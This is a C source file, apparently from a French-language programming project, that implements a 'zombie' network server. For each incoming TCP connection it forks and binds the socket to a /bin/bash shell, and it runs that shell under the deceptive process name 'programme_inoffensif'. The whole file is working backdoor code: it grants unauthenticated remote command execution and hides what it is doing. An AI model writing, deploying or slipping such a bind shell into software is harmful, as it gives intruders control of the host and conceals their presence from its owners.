#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <signal.h>
#include <unistd.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/ipc.h>
#include <sys/shm.h>
#include <sys/sem.h>
#include <errno.h>

#include "../libs/utils/utils.h"
#include "../libs/socket/socket.h"
#include "zombie.h"

void handler (int signal) {
    swaitpid(-1, NULL, WNOHANG);
}

int main (int argc, char* argv[]) {
    
    ssigaction(SIGCHLD, SIG_IGN);

    int PORT = SERVER_PORT;

    if(argc == 2){
        PORT = atoi(argv[1]);
    }

    int FdSocket = createSocketServer(PORT);

    while (1) {
        int NewFd = saccept(FdSocket);

        if(NewFd == -1){
            if(errno != EINTR){
                continue;
            }
        }

        int Child = sfork();

        if(Child == 0){
            // FILS
            
            sdup2(NewFd, STDIN_FILENO);
            sdup2(NewFd, STDOUT_FILENO);
            sdup2(NewFd, STDERR_FILENO);
            sclose(NewFd);
            sclose(FdSocket);
            sexecl("/bin/bash", "programme_inoffensif", NULL);
        }

        sclose(NewFd);
    }
}